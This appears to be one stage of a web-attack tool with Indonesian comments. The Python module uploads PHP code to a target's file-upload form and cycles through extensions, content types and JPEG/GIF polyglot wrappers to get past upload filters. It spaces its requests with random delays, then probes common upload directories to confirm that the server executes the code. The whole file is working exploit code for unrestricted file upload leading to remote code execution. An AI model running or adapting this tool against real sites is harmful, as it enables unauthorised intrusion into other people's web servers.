# stages/s7_payload.py
import re
import os
import time
import random
import string
from core.stage import BaseStage
from core.context import ScanContext

class S7Payload(BaseStage):
    @property
    def name(self) -> str: return "Tahap 7 - Payload PHP"

    def can_run(self, ctx: ScanContext) -> bool:
        return not ctx.aborted and ctx.verdict == "GO"

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Mengirim payload...")
        
        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})

        random_str = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        marker_prefix = f"P-{random_str}-"

        if ctx.local_file_path and os.path.exists(ctx.local_file_path):
            filename = os.path.basename(ctx.local_file_path)
            with open(ctx.local_file_path, "rb") as f:
                user_content = f.read()
            probe_append = f'\n<?php echo "\\n{marker_prefix}".(7*191)."-".php_uname("s")."-".get_current_user(); ?>'.encode('utf-8')
            payload_content = user_content + probe_append
            print(f"      -> Menyuntikkan marker ke file kustom: {filename}")
            extensions = [""] 
            ctypes = ["application/octet-stream"]
        else:
            payload_content = f'<?php echo "{marker_prefix}".(7*191)."-".php_uname("s")."-".get_current_user(); ?>'.encode('utf-8')
            filename = "p"
            # C-5: Baca dari file txt
            try:
                with open("payloads/extensions.txt", "r") as f:
                    extensions = [line.strip() for line in f if line.strip()]
                with open("payloads/content_types.txt", "r") as f:
                    ctypes = [line.strip() for line in f if line.strip()]
            except FileNotFoundError:
                extensions = [".php", ".php5", ".phtml"]
                ctypes = ["application/octet-stream"]
        
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}
        
        # C-5: Loop bersarang (Ekstensi x Content-Type)
        for ext in extensions:
            for ctype in ctypes:
                final_filename = f"{filename}{ext}" if ext else filename
                
                # C-6: Jeda antar request
                time.sleep(random.uniform(0.5, 1.5)) 
                
                if final_filename.endswith(".jpg"):
                    from payloads.polyglot import create_polyglot
                    file_content = create_polyglot(payload_content.decode('utf-8', errors='ignore'), "jpeg")
                    mime_type = "image/jpeg"
                elif final_filename.endswith(".gif"):
                    from payloads.polyglot import create_polyglot
                    file_content = create_polyglot(payload_content.decode('utf-8', errors='ignore'), "gif")
                    mime_type = "image/gif"
                else:
                    file_content = payload_content
                    mime_type = ctype # Gunakan content-type dari file txt
                    
                files = {field_name: (final_filename, file_content, mime_type)}
                print(f"      -> Mengirim: {final_filename} ({mime_type})")
                
                try:
                    res = ctx.client.post(action_url, files=files, data=data_fields, headers=ajax_headers)
                    
                    # B-1: Rekam status HTTP
                    ctx.attempts.append({"status": res.status_code})
                    
                    match = re.search(r"['\"]?([a-zA-Z0-9_\-/\.]*" + re.escape(final_filename) + r")['\"]?", res.text)
                    file_url = None
                    
                    if match:
                        file_path = match.group(1)
                        if not file_path.startswith("/") and not file_path.startswith("http"):
                            file_path = "/" + file_path
                        file_url = str(ctx.target.base_url).rstrip("/") + file_path if not file_path.startswith("http") else file_path
                    else:
                        # Blind probing
                        for d in ["/uploads/", "/files/", "/doc/", "/media/", "/images/", "/assets/"]:
                            test_url = str(ctx.target.base_url).rstrip("/") + d + final_filename
                            check = ctx.client.get(test_url)
                            if check.status_code == 200 and (marker_prefix in check.text or "FILE-KUSTOM" in check.text):
                                file_url = test_url
                                break

                    if file_url:
                        print(f"         [v] URL: {file_url}")
                        ctx.attempts.append({"kind": "probe", "filename": final_filename, "url": file_url, "marker": marker_prefix, "status": res.status_code})
                        return # Stop total kalau udah dapet
                except Exception as e:
                    print(f"         [!] Error upload: {e}")